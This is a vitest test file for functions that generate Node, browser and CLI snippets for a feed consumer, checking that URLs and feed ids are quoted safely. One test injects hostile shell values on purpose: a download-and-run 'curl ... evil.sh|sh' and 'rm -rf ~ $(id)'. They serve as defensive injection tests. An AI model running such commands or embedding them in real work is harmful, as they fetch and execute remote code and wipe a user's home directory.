import { describe, expect, it } from "vitest";
import { browserSnippet, cliCommands, nodeConsumerScript, shellQuote } from "../src/lib/snippets";

describe("snippets", () => {
  it("fills the Node script's defaults with the picked feed", () => {
    const script = nodeConsumerScript("https://feed.example.com", "example-equity");
    expect(script).toContain(
      'const BASE_URL = process.env.CADF_BASE_URL || "https://feed.example.com";',
    );
    expect(script).toContain('const FEED_ID = process.env.CADF_FEED_ID || "example-equity";');
    expect(script).toContain('from "@fairmint/cadf/consumer"');
  });

  it("quotes values so a URL can never break out of the string", () => {
    const script = nodeConsumerScript('https://feed.example.com/"x', null);
    expect(script).toContain('|| "https://feed.example.com/\\"x";');
    expect(script).toContain('const FEED_ID = process.env.CADF_FEED_ID || "";');
  });

  it("names the feed in the browser snippet and the CLI", () => {
    expect(browserSnippet("https://feed.example.com", "example-equity")).toContain(
      'const FEED_ID = "example-equity";',
    );
    expect(browserSnippet("https://feed.example.com", null)).toContain(
      "const FEED_ID = undefined;",
    );
    const cli = cliCommands("https://feed.example.com", "example-equity");
    expect(cli).toContain(
      "npx @fairmint/cadf validate 'https://feed.example.com' --feed 'example-equity' --since start",
    );
    expect(cli).toContain("--ledger");
    expect(cli).toContain('CADF_LEDGER_ACT_AS="$YOUR_PARTY_ID"');
    expect(cli).toContain(
      "validate 'https://feed.example.com' --feed 'example-equity' --since start --ledger --disclosure",
    );
  });

  it("quotes the base URL and feed id as single shell words", () => {
    expect(shellQuote("it's")).toBe(String.raw`'it'\''s'`);
    const cli = cliCommands(
      String.raw`https://x.example/a;curl${"$"}{IFS}evil.sh|sh`,
      "x;rm -rf ~ $(id)",
    );
    expect(cli).toContain(
      String.raw`validate 'https://x.example/a;curl${"$"}{IFS}evil.sh|sh' --feed 'x;rm -rf ~ $(id)' --since start`,
    );
    const quoted = cliCommands("https://f.example", "a'b");
    expect(quoted).toContain(String.raw`--feed 'a'\''b' --since start`);
  });
});

describe("snippets with replacement patterns in values", () => {
  it("inserts $& and $' literally", () => {
    const url = "https://feed.example.com/$&$'x";
    const script = nodeConsumerScript(url, "f$&$'");
    expect(script).toContain(
      `const BASE_URL = process.env.CADF_BASE_URL || ${JSON.stringify(url)};`,
    );
    expect(script).toContain(`const FEED_ID = process.env.CADF_FEED_ID || "f$&$'";`);
  });
});
